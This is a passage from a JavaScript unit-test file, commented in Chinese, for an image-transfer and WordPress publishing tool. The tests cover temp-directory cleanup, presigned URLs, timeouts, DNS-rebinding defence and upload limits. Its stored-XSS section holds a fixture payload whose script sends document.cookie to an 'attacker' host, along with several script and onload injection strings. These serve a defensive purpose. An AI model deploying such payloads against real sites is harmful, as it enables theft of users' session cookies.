    r = await resolveImageBytes({ src: "https://cdn.example/hang.png" }, { fetchImpl: fakeFetchHang, bodyReadTimeoutMs: 300, resolver: offlineResolver });
    check("响应体读取单独计时: 挂起流按 bodyReadTimeoutMs 超时", !!r.error && r.error.includes("超时") && Date.now() - t0 < 5_000, `${JSON.stringify(r).slice(0, 120)} elapsed=${Date.now() - t0}`);
    fs.rmSync(ws, { recursive: true, force: true });
  }

  /* ===== 13. 临时目录: 引用计数 + 零残留 ===== */
  {
    const storeRoot = path.join(os.tmpdir(), `pub_unit_store_${Date.now().toString(36)}`);
    const store = createImageTempStore({ root: storeRoot });
    const a = store.acquire("https://cdn.example/pic 一号.png");
    const b = store.acquire("https://cdn.example/pic 一号.png"); // 同 URL 复用同一目录
    check("mkdtemp 每 URL 独立目录 + 同 URL 引用计数复用", a.dir === b.dir && path.basename(a.file) === "pic 一号.png", `${a.file} vs ${b.file}`);
    store.write("https://cdn.example/pic 一号.png", Buffer.from("x"));
    store.release("https://cdn.example/pic 一号.png");
    check("释放一次引用后目录仍在（计数保活）", fs.existsSync(a.dir));
    store.release("https://cdn.example/pic 一号.png");
    check("最后一个引用释放后目录删除", !fs.existsSync(a.dir));
    store.acquire("https://cdn.example/other.png");
    store.dispose();
    check("dispose 兜底后零残留", fs.existsSync(storeRoot) && fs.readdirSync(storeRoot).length === 0, JSON.stringify(fs.readdirSync(storeRoot)));
    fs.rmSync(storeRoot, { recursive: true, force: true });
  }

  /* ===== 14. collectImageRefs: 链接上下文排除 ===== */
  check("collectImageRefs: Markdown 链接不算图片引用", collectImageRefs("[文档](https://e.com/manual.png)").length === 0, JSON.stringify(collectImageRefs("[文档](https://e.com/manual.png)")));
  check("collectImageRefs: md 图片语法仍提取 1 条", collectImageRefs("![x](https://e.com/a.png)").length === 1);
  check("collectImageRefs: 裸 URL 仍是图片引用（兜底语义保留）", collectImageRefs("见 https://e.com/y.png 图").length === 1);
  check("collectImageRefs: 代码块里的引用剥离（不回退）", collectImageRefs("```md\n![示例](https://example.com/in-code.png)\n```\n\n![真图](https://example.com/real.png)").every((r) => !r.src.includes("in-code")));

  /* ===== 15. 图片落点路由 / needRetry / 完整 sha256 key ===== */
  {
    const cfg = {
      ...cfgBase, minioPrefix: "dev/test", minioPublicBase: `${cfgBase.minioEndpoint}/${cfgBase.minioBucket}`,
      wpUrl: "https://wp.example", wpUser: "u", wpAppPassword: "p",
    };
    check("resolveImageTarget: auto + private → wp-media", resolveImageTarget(cfg, "private") === "wp-media");
    check("resolveImageTarget: auto + 公开 → minio", resolveImageTarget(cfg, "publish") === "minio");
    check("resolveImageTarget: 私有桶 + private → minio-presign", resolveImageTarget({ ...cfg, minioPrivateBucket: true }, "private") === "minio-presign");
    check("resolveImageTarget: 强制 minio 不受 status 影响", resolveImageTarget({ ...cfg, imageTarget: "minio" }, "private") === "minio");
    // 公开文档 + 本地图片成功: key 用完整 64 位 sha256
    const ws = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_tr_"));
    fs.writeFileSync(path.join(ws, "p.png"), PNG_BYTES);
    const uploadedUrls = new Set();
    const fakeS3 = async (url, opts = {}) => {
      if (opts.method === "PUT") { uploadedUrls.add(url); return fakeRes({ ok: true, status: 200, text: async () => "" }); }
      return fakeRes({ ok: uploadedUrls.has(url), status: uploadedUrls.has(url) ? 200 : 404 });
    };
    const out = await transferImagesToMinio(cfg, [{ src: "p.png", alt: "" }], { baseDirs: [ws], fetchImpl: fakeS3 });
    const entry = out.get("p.png");
    check("公开文档: 转存成功且 key 为完整 64 位 sha256（不再是 16 位截断）",
      !!entry?.url && /^[0-9a-f]{64}\.png$/.test(entry.key.split("/").pop()), JSON.stringify(entry));
    // 私密文档 + 转存失败 → needRetry
    const fakeS3Down = async () => { throw new Error("boom"); };
    const outPriv = await transferImagesToMinio(cfg, [{ src: "https://cdn.example/x.png", alt: "" }], { baseDirs: [ws], docStatus: "private", fetchImpl: fakeS3Down });
    check("私密文档: 图片失败带 needRetry 标记（待重试不发布）", imagesNeedRetry([...outPriv.values()]) && outPriv.get("https://cdn.example/x.png").needRetry === true, JSON.stringify([...outPriv.entries()]));
    const outPub = await transferImagesToMinio(cfg, [{ src: "https://cdn.example/x.png", alt: "" }], { baseDirs: [ws], fetchImpl: fakeS3Down });
    check("公开文档: 图片失败仅保留原 URL 语义（无 needRetry）", !imagesNeedRetry([...outPub.values()]), JSON.stringify([...outPub.entries()]));
    // 私密文档成功路径 → WP 媒体库（不碰 MinIO 匿名桶）
    const calls = [];
    const fakeWpMedia = async (url, opts = {}) => {
      calls.push(url);
      return fakeRes({ ok: true, status: 201, text: async () => JSON.stringify({ id: 9, source_url: "https://wp.example/wp-content/uploads/2026/11/p.png" }) });
    };
    const outWp = await transferImagesToMinio(cfg, [{ src: "p.png", alt: "" }], { baseDirs: [ws], docStatus: "private", fetchImpl: fakeWpMedia });
    check("私密文档: 图片上传到 WP 媒体库（URL 非 MinIO 匿名桶直链）",
      outWp.get("p.png")?.url === "https://wp.example/wp-content/uploads/2026/11/p.png" && calls.length === 1 && calls[0].includes("/wp-json/wp/v2/media"), JSON.stringify([...outWp.entries()]));
    // 私有桶 + private → 预签名 URL
    const outSig = await transferImagesToMinio({ ...cfg, minioPrivateBucket: true }, [{ src: "p.png", alt: "" }], { baseDirs: [ws], docStatus: "private", fetchImpl: fakeS3 });
    check("私有桶私密文档: 返回带 X-Amz-Signature 的预签名 URL", /X-Amz-Signature=[0-9a-f]{64}/.test(outSig.get("p.png")?.url || ""), JSON.stringify(outSig.get("p.png")));
    // 默认临时根目录零残留（transferImagesToMinio 每次 dispose）
    const defaultStoreRoot = path.join(os.tmpdir(), "doubao-publish-img");
    check("transferImagesToMinio 任务结束临时目录零残留", fs.existsSync(defaultStoreRoot) ? fs.readdirSync(defaultStoreRoot).length === 0 : true, JSON.stringify(fs.existsSync(defaultStoreRoot) ? fs.readdirSync(defaultStoreRoot) : []));
    // wpUploadMedia 独立单测: 200 但缺 source_url → 抛错
    let threw = "";
    try { await wpUploadMedia(cfg, { filename: "a.png", bytes: PNG_BYTES }, { fetchImpl: async () => fakeRes({ ok: true, status: 200, text: async () => JSON.stringify({ id: 1 }) }) }); } catch (e) { threw = e.message; }
    check("wpUploadMedia: 200 缺 source_url → 抛错", threw.includes("source_url"), threw);
    fs.rmSync(ws, { recursive: true, force: true });
  }

  /* ===== 16. 真实回环 server: 64MB 响应体 + imageMaxBytes=1024（F8+F9 实测口径）===== */
  {
    // 真实 socket + 真实 fetch + 真实流式 body —— 此前该口径只有 fake ReadableStream 近似。
    // 走 allowPrivateImages=true 显式放开回环图源（SSRF 闸对 127.0.0.1 拒绝是另一组用例的职责）。
    const TOTAL = 64 * 1024 * 1024;
    const chunk = Buffer.alloc(1024 * 1024, 7);
    let sent = 0;
    const server = http.createServer((req, res) => {
      res.writeHead(200, { "content-type": "image/png", "content-length": String(TOTAL) });
      sent = 0;
      const timer = setInterval(() => {
        if (res.writableEnded || res.destroyed) { clearInterval(timer); return; }
        try {
          res.write(chunk);
          sent += chunk.length;
          if (sent >= TOTAL) { clearInterval(timer); res.end(); }
        } catch { clearInterval(timer); }
      }, 5);
      res.on("close", () => clearInterval(timer));
      res.on("error", () => {});
    });
    server.on("error", () => {});
    await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
    const port = server.address().port;
    const rssBefore = process.memoryUsage().rss;
    let rssPeak = rssBefore;
    const sampler = setInterval(() => { rssPeak = Math.max(rssPeak, process.memoryUsage().rss); }, 20);
    const r64 = await resolveImageBytes({ src: `http://127.0.0.1:${port}/big.png` }, { allowPrivateImages: true, imageMaxBytes: 1024 });
    clearInterval(sampler);
    const growthMB = (rssPeak - rssBefore) / 1024 / 1024;
    check("真实 64MB 响应体: imageMaxBytes=1024 → 超限报错且不产出 bytes",
      !!r64.error && r64.error.includes("图片超过大小上限") && !r64.bytes, JSON.stringify(r64).slice(0, 120));
    check("真实 64MB 响应体: 进程峰值 RSS 不随响应体线性增长（阈值 32MB ≪ 64MB）",
      growthMB < 32, `peak growth=${growthMB.toFixed(1)}MB`);
    server.close();
    server.closeAllConnections?.(); // 客户端已 abort，立即回收 socket 让进程可退出
  }

  /* ===== 17. 预签名 URL: 可验证过期与防篡改（④① 实测口径）===== */
  {
    const cfgU = { ...cfgBase, minioPrefix: "dev" };
    const objUrl = minioObjectUrl(cfgU, "dev/x.png").url;
    const amzDate = "20261103T000000Z";
    const s1 = s3PresignedUrl({ url: objUrl, expiresInSec: 600, accessKey: "AK", secretKey: "SK", amzDate });
    const s1b = s3PresignedUrl({ url: objUrl, expiresInSec: 600, accessKey: "AK", secretKey: "SK", amzDate });
    const q = new URL(s1).searchParams;
    check("预签名确定性: 固定参数两次签名逐字一致（可服务端复核）",
      s1 === s1b && q.get("X-Amz-Expires") === "600" && q.get("X-Amz-Date") === amzDate
      && /^[0-9a-f]{64}$/.test(q.get("X-Amz-Signature") || ""));
    const s2 = s3PresignedUrl({ url: objUrl, expiresInSec: 601, accessKey: "AK", secretKey: "SK", amzDate });
    const s3 = s3PresignedUrl({ url: minioObjectUrl(cfgU, "dev/y.png").url, expiresInSec: 600, accessKey: "AK", secretKey: "SK", amzDate });
    const s4 = s3PresignedUrl({ url: objUrl, expiresInSec: 600, accessKey: "AK", secretKey: "WRONG", amzDate });
    const sig = q.get("X-Amz-Signature");
    check("预签名防篡改: 改过期时间/对象 key/密钥任一项 → 签名随之改变（过期与内容绑定可检出）",
      sig !== new URL(s2).searchParams.get("X-Amz-Signature")
      && sig !== new URL(s3).searchParams.get("X-Amz-Signature")
      && sig !== new URL(s4).searchParams.get("X-Amz-Signature"));
  }

  /* ===== 18. 出站超时真实生效（延迟 server 实测 abort 时刻）+ 同内容 key 幂等 ===== */
  {
    // 18.1 fetchT 的 timeoutMs 真实生效: 回环 server 2 秒后才响应，出站预算 400ms ——
    //      客户端必须在 ~400ms 级别 abort（而非等满 2s 或无限挂起）。
    const slow = http.createServer((req, res) => { setTimeout(() => { res.writeHead(200); res.end("late"); }, 2000); });
    await new Promise((resolve) => slow.listen(0, "127.0.0.1", resolve));
    const slowPort = slow.address().port;
    const t0 = Date.now();
    const rSlow = await resolveImageBytes({ src: `http://127.0.0.1:${slowPort}/late.png` }, { allowPrivateImages: true, fetchTimeoutMs: 400, imageMaxBytes: 1024 });
    const elapsed = Date.now() - t0;
    check(`出站超时真实生效: 400ms 预算对 2s 延迟 server 提前 abort（elapsed=${elapsed}ms）`,
      !!rSlow.error && elapsed < 1500, `error=${rSlow.error || "(无)"} elapsed=${elapsed}`);
    slow.close();
    slow.closeAllConnections?.();
    // 18.2 同内容两次上传: key 相同（完整 sha256）+ 第二次探测命中 existed=true，绝不二次 PUT；
    //      改动 1 字节 → key 必须不同（撞 key 即错图）。
    const cfgK = { ...cfgBase, minioPrefix: "dev/idem", minioPublicBase: `${cfgBase.minioEndpoint}/${cfgBase.minioBucket}` };
    const wsK = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_idem_"));
    fs.writeFileSync(path.join(wsK, "a.png"), PNG_BYTES);
    fs.writeFileSync(path.join(wsK, "b.png"), Buffer.concat([PNG_BYTES, Buffer.from("x")])); // +1 字节
    const putUrls = [];
    const fakeS3Idem = async (url, opts = {}) => {
      if (opts.method === "PUT") { putUrls.push(url); return fakeRes({ ok: true, status: 200, text: async () => "" }); }
      return fakeRes({ ok: putUrls.includes(url), status: putUrls.includes(url) ? 200 : 404 });
    };
    const o1 = await transferImagesToMinio(cfgK, [{ src: "a.png", alt: "" }], { baseDirs: [wsK], fetchImpl: fakeS3Idem });
    const o2 = await transferImagesToMinio(cfgK, [{ src: "a.png", alt: "" }], { baseDirs: [wsK], fetchImpl: fakeS3Idem });
    const o3 = await transferImagesToMinio(cfgK, [{ src: "b.png", alt: "" }], { baseDirs: [wsK], fetchImpl: fakeS3Idem });
    check("同内容两次: key 一致且第二次 existed=true（探测命中复用，不重传）",
      o1.get("a.png").key === o2.get("a.png").key && o2.get("a.png").existed === true,
      JSON.stringify({ k1: o1.get("a.png").key, k2: o2.get("a.png").key, existed: o2.get("a.png").existed }));
    check("改动 1 字节: key 不同（完整 sha256 抗撞）且与原 key 各自成对象",
      o3.get("b.png").key !== o1.get("a.png").key && new Set(putUrls).size === 2,
      JSON.stringify({ puts: putUrls.length, keys: [o1.get("a.png").key, o3.get("b.png").key] }));
    fs.rmSync(wsK, { recursive: true, force: true });
  }

  /* ===== 18. S2 DNS rebinding: 校验与建连共用一次解析（IP 固定，默认路径）===== */
  {
    // 默认路径（不注入 fetchImpl）: 校验解析与实际建连共用同一份解析结果 —— 即使攻击者在
    // 「校验后」用 TTL=0 DNS 翻转 A 记录，也没有第二次解析可触发（pinnedRequest 的自定义
    // lookup 恒返回校验通过的 IP）。回环 server 计数器证明连接不会落到本地服务。
    let serverHits = 0;
    const server = http.createServer((req, res) => { serverHits++; res.writeHead(200); res.end("LEAK"); });
    server.on("error", () => {});
    await new Promise((r) => server.listen(0, "127.0.0.1", r));
    const port = server.address().port;
    let lookupCalls = 0;
    const oncePublic = async () => { lookupCalls++; return [{ address: "203.0.113.7", family: 4 }]; }; // TEST-NET-3，不可路由
    let err = "";
    try {
      await fetchPublicUrl(`http://rebind.attacker.example:${port}/img.png`, { resolver: oncePublic, timeoutMs: 1500 });
    } catch (e) { err = e.message; }
    check("S2: 校验解析仅一次（连接复用校验 IP，undici 二次解析被绕开）", lookupCalls === 1, `calls=${lookupCalls} err=${err.slice(0, 120)}`);
    check("S2: 连接对端即校验通过的 IP —— 回环 server 零命中（翻转内容不可达，fail-closed）",
      serverHits === 0, `hits=${serverHits} err=${err.slice(0, 160)}`);
    server.close();
    server.closeAllConnections?.();
  }

  /* ===== 19. S3 存储型 XSS: 标记黑名单 + 魔数白名单（不信任声明的 Content-Type）===== */
  {
    const htmlPayload = Buffer.from('<!DOCTYPE html><html><body><h1>hi</h1><script>fetch("http://attacker/?c="+document.cookie)</script></body></html>');
    const htmlFetch = (payload, headers) => async () => fakeRes({ ok: true, headers, body: streamOf([payload]) });
    let r = await resolveImageBytes({ src: "https://cdn.example/payload.png" },
      { fetchImpl: htmlFetch(htmlPayload, { "content-type": "image/png" }), resolver: offlineResolver });
    check("S3: HTML payload 声称 image/png → 标记黑名单拒传（MinIO 源存储型 XSS 防线）",
      !!r.error && r.error.includes("HTML/可执行标记"), JSON.stringify(r).slice(0, 140));
    for (const [label, head] of [
      ["<script> 起头", "<script>alert(1)</script>"],
      ["<html> 起头", "<html><body>x</body></html>"],
      ["<body onload> 起头", "<body onload=alert(1)>"],
      ["<iframe> 起头", '<iframe src="javascript:1"></iframe>'],
      ["BOM+空白后 <!DOCTYPE", "﻿  <!DOCTYPE html><p>x</p>"],
    ]) {
      r = await resolveImageBytes({ src: "https://cdn.example/x.png" },
        { fetchImpl: htmlFetch(Buffer.from(head), { "content-type": "image/png" }), resolver: offlineResolver });
      check(`S3: ${label} 声称 image/png → 拒传`, !!r.error && (r.error.includes("HTML/可执行标记") || r.error.includes("魔数嗅探命中")),
        JSON.stringify(r).slice(0, 120));
    }
    // 魔数白名单: 非图像字节声称 image/png → 拒（不信任 image/* 声明）
    r = await resolveImageBytes({ src: "https://cdn.example/exe.png" },
      { fetchImpl: htmlFetch(Buffer.from("MZ\x90\x00fake-PE"), { "content-type": "image/png" }), resolver: offlineResolver });
    check("S3: 非图像魔数（MZ）声称 image/png → 白名单拒传", !!r.error && r.error.includes("魔数不在白名单"), JSON.stringify(r).slice(0, 140));
    // 真图像 + 撒谎/缺失声明 → 以魔数为准放行并按魔数命名（contentType 不再取自响应方）
    const magicCases = [
      ["png", PNG_BYTES, "png", "image/png"],
      ["jpeg", Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46]), "jpg", "image/jpeg"],
      ["gif", Buffer.from("GIF89a\x01\x00\x01\x00"), "gif", "image/gif"],
      ["webp", Buffer.concat([Buffer.from("RIFF"), Buffer.alloc(4), Buffer.from("WEBP")]), "webp", "image/webp"],
      ["bmp", Buffer.from("BM\x00\x00\x00\x00"), "bmp", "image/bmp"],
    ];
    for (const [name, bytes, ext, ct] of magicCases) {
      const rr = await resolveImageBytes({ src: "https://cdn.example/noext" },
        { fetchImpl: htmlFetch(bytes, {}), resolver: offlineResolver });
      check(`S3 魔数白名单: ${name} 无扩展名无 CT → 放行且按魔数命名`,
        !!rr.bytes && rr.ext === ext && rr.contentType === ct, JSON.stringify({ ext: rr.ext, ct: rr.contentType, err: rr.error }).slice(0, 120));
    }
    // 本地同源缺陷同防: .png 文件内容为 HTML → 拒传
    const ws2 = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_s3_"));
    fs.writeFileSync(path.join(ws2, "payload.png"), htmlPayload);
    r = await resolveImageBytes({ src: "payload.png" }, { baseDirs: [ws2] });
    check("S3 本地: .png 内容为 HTML → 标记黑名单拒传", !!r.error && r.error.includes("HTML/可执行标记"), JSON.stringify(r).slice(0, 140));
    fs.rmSync(ws2, { recursive: true, force: true });
  }

  /* ===== 20. publish-limit 定额池 + fetchCategories 注入（cmdPublish 编排，主文件导入，离线桩） ===== */
  {
    const tmpL = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_limit_"));
    const wsL = new Workspace(path.join(tmpL, "workspace"));
    wsL.ensureDirs();
    // publish.json 形状同 selftest 发布编排块（1679-1683）: 全部 impl 客户端走桩，绝不触网
    fs.writeFileSync(path.join(wsL.root, "publish.json"), JSON.stringify({
      wpUrl: "http://wp.test", wpUser: "u", wpAppPassword: "p", wpStatus: "publish",
      minioEndpoint: "http://minio.test", minioBucket: "b", minioAccessKey: "ak", minioSecretKey: "sk",
      minioPrefix: "pre", minioPublicBase: "http://cdn.test",
    }), "utf8");
    // manifest: p1 已发布（post_id=901）、nr 待重试、a3/a1/a5/a2/a4 未发布 —— exported_at 依次 01-01..01-07
    const limDir = path.join(wsL.root, "exports", "限额");
    fs.mkdirSync(limDir, { recursive: true });
    const limSpec = [
      ["p1", "2026-01-01", { post_id: 901, link: "http://wp.test/?p=901", status: "publish" }],
      ["nr", "2026-01-02", { needRetry: true }],
      ["a3", "2026-01-03", null],
      ["a1", "2026-01-04", null],
      ["a5", "2026-01-05", null],
      ["a2", "2026-01-06", null],
      ["a4", "2026-01-07", null],
    ];
    const manifestL = {};
    for (const [id, exportedAt, publish] of limSpec) {
      fs.writeFileSync(path.join(limDir, id + ".md"), "# 标题" + id + "\n\n正文\n", "utf8");
      manifestL[id] = {
        id, status: "exported", title: "标题" + id, safe_title: "标题" + id,
        export_dir: "exports/限额", files: { md: "exports/限额/" + id + ".md" },
        message_count: 1, conversation_id: null, created_at: "2026-01-01T00:00:00",
        updated_at: exportedAt, exported_at: exportedAt,
        ...(publish ? { publish } : {}),
      };
    }
    wsL.saveManifest(manifestL);
    // 桩工厂: [B][C][D] 复用同一份自动继承；fetchCategories 必须注入（缺省会回退真实
    // wpFetchCategories 向 http://wp.test 真发 GET，违反本文件「不触网」头注）。
    const mkStubs = () => {
      const created = [];
      let seq = 0;
      const clients = {
        transferImages: async (cfg2, refs) => {
          const m = new Map();
          for (const ref of refs) m.set(ref.src, { url: "https://cdn.test/" + encodeURIComponent(ref.src), key: "k-" + ref.src, existed: false });
          return m;
        },
        resolveImage: async () => ({ error: "离线桩" }),
        findPostByTitle: async () => null,
        resolveTerms: async () => ({ ids: [], missing: [] }),
        createPost: async (cfg2, fields) => { seq++; created.push(String(fields.title || "")); return { id: 8000 + seq, link: "http://wp.test/?p=" + (8000 + seq), status: "publish" }; },
        updatePost: async (cfg2, id) => ({ id, link: "http://wp.test/?p=" + id, status: "publish" }),
        fetchCategories: async () => [],
        created,
      };
      return clients;
    };
    const stubs = mkStubs();
    // [A] limit=2: 只发最早 2 篇（needRetry/已发布不入池），其余原样不动
    const rA = await cmdPublish(wsL, { all: true, limit: 2, clients: stubs });
    const idsA = new Set(rA.published.map((p) => p.id));
    const mA = wsL.loadManifest();
    check("publish-limit: 5 篇未发布 limit=2 → 只发最早 2 篇且 limitApplied=2",
      rA.ok && rA.limitApplied === 2 && idsA.size === 2 && idsA.has("a1") && idsA.has("a3"),
      JSON.stringify({ published: [...idsA], skipped: rA.skipped.map((s) => s.id + ":" + s.reason.slice(0, 12)) }));
    check("publish-limit: 未入选的 a2/a4/a5 无 publish 字段（其余不动）",
      !mA.a2.publish && !mA.a4.publish && !mA.a5.publish,
      JSON.stringify({ a2: mA.a2.publish ?? null, a4: mA.a4.publish ?? null, a5: mA.a5.publish ?? null }));
    // [B] needRetry/已发布不入池: 未触碰、未建文
    check("publish-limit: 已发布 p1 post_id 不变、待重试 nr 保持 needRetry（均未占配额未建文）",
      mA.p1.publish.post_id === 901 && mA.nr.publish.needRetry === true && !mA.nr.publish.post_id
      && stubs.created.every((t) => !t.includes("p1") && !t.includes("nr")),
      JSON.stringify({ p1: mA.p1.publish, nr: mA.nr.publish, created: stubs.created }));
    // [C] limit 超过池大小 = 全发（a1/a3 已发布在 limit 下不入池）
    const rC = await cmdPublish(wsL, { all: true, limit: 99, clients: stubs });
    const idsC = new Set(rC.published.map((p) => p.id));
    check("publish-limit: limit 超过池大小 → 全发（a2/a4/a5）且 limitApplied=3",
      rC.ok && rC.limitApplied === 3 && idsC.size === 3 && idsC.has("a2") && idsC.has("a4") && idsC.has("a5"),
      JSON.stringify({ published: [...idsC], limitApplied: rC.limitApplied }));
    // [D] needRetry 重试语义不回退: id 路径重跑 nr → 仍进 failed 且带 needRetry
    fs.writeFileSync(path.join(limDir, "nr.md"), "# 标题nr\n\n![配图](missing-nr.png)\n\n正文\n", "utf8");
    const rD = await cmdPublish(wsL, {
      id: "nr",
      clients: {
        ...stubs,
        transferImages: async (cfg2, refs) => {
          const m = new Map();
          for (const ref of refs) m.set(ref.src, { error: "桩失败", needRetry: true });
          return m;
        },
      },
    });
    check("publish-limit: needRetry 重跑仍不发布（failed 带 needRetry 标记，语义不回退）",
      rD.ok === false && rD.failed.some((f) => f.id === "nr" && f.needRetry === true),
      JSON.stringify(rD.failed));
    // [E] fetchCategories 注入成功: 缓存落盘 + result.categories
    const CATS = [{ id: 3, slug: "news", name: "新闻", count: 12 }];
    fs.writeFileSync(path.join(limDir, "fc.md"), "# 标题fc\n\n正文\n", "utf8");
    const mE = wsL.loadManifest();
    mE.fc = { id: "fc", status: "verified", title: "标题fc", safe_title: "标题fc", export_dir: "exports/限额", files: { md: "exports/限额/fc.md" }, message_count: 1, conversation_id: null, created_at: "2026-01-01T00:00:00", updated_at: "2026-01-01T00:00:00" };
    wsL.saveManifest(mE);
    const rE = await cmdPublish(wsL, { id: "fc", clients: { ...stubs, fetchCategories: async () => CATS } });
    let cacheE = null;
    try { cacheE = JSON.parse(fs.readFileSync(path.join(wsL.root, PUBLISH_CATEGORIES_CACHE_FILE), "utf8")); } catch { cacheE = null; } // 缓存缺失按 null（旧产物未写缓存时这里优雅 FAIL，不让异常截断 [F][G]）
    check("publish-categories 注入: result.categories 挂注入值且缓存文件 {fetchedAt, categories} 深等",
      rE.ok && Array.isArray(rE.categories) && rE.categories[0].slug === "news"
      && !!cacheE && typeof cacheE.fetchedAt === "string" && JSON.stringify(cacheE.categories) === JSON.stringify(CATS),
      JSON.stringify({ cats: rE.categories, cache: cacheE }).slice(0, 200));
    // [F] fetchCategories 注入抛错: 仅告警不阻断发布
    fs.writeFileSync(path.join(limDir, "fe.md"), "# 标题fe\n\n正文\n", "utf8");
    const mF = wsL.loadManifest();
    mF.fe = { id: "fe", status: "verified", title: "标题fe", safe_title: "标题fe", export_dir: "exports/限额", files: { md: "exports/限额/fe.md" }, message_count: 1, conversation_id: null, created_at: "2026-01-01T00:00:00", updated_at: "2026-01-01T00:00:00" };
    wsL.saveManifest(mF);
    const rF = await cmdPublish(wsL, { id: "fe", clients: { ...stubs, fetchCategories: async () => { throw new Error("栏目桩故障"); } } });
    check("publish-categories 注入抛错: 发布继续（published 1 篇）且 result.categories 为 null",
      rF.ok === true && rF.published.length === 1 && rF.categories === null,
      JSON.stringify({ ok: rF.ok, published: rF.published.map((p) => p.id), cats: rF.categories }));
    // [G] wpFetchCategories 引擎桩: 数组校验 + 实体解码 + count 归一
    const catsG = await wpFetchCategories({ ...cfgBase, wpUrl: "https://wp.example", wpUser: "u", wpAppPassword: "p" }, {
      fetchImpl: async () => fakeRes({
        ok: true, headers: { "content-type": "application/json" },
        text: async () => JSON.stringify([{ id: 7, slug: "s&l", name: "技术&amp;生活", count: "3" }]),
      }),
    });
    check("wpFetchCategories: 引擎桩返回 {id,slug,name(实体解码),count(数字归一)}",
      Array.isArray(catsG) && catsG.length === 1 && catsG[0].id === 7 && catsG[0].slug === "s&l"
      && catsG[0].name === "技术&生活" && catsG[0].count === 3,
      JSON.stringify(catsG));
    fs.rmSync(tmpL, { recursive: true, force: true });
  }

  console.log("");
  if (fails.length) {
    console.error(`PUBLISH UNIT FAIL — ${fails.length}/${n} 项未通过: ${fails.join("; ")}`);
    process.exit(2);
  }
  console.log(`PUBLISH UNIT PASS — ${n} 项全部通过（离线 fake，不触网）`);
}

main().catch((e) => {
  console.error("PUBLISH UNIT 异常:", e);
  process.exit(1);
});
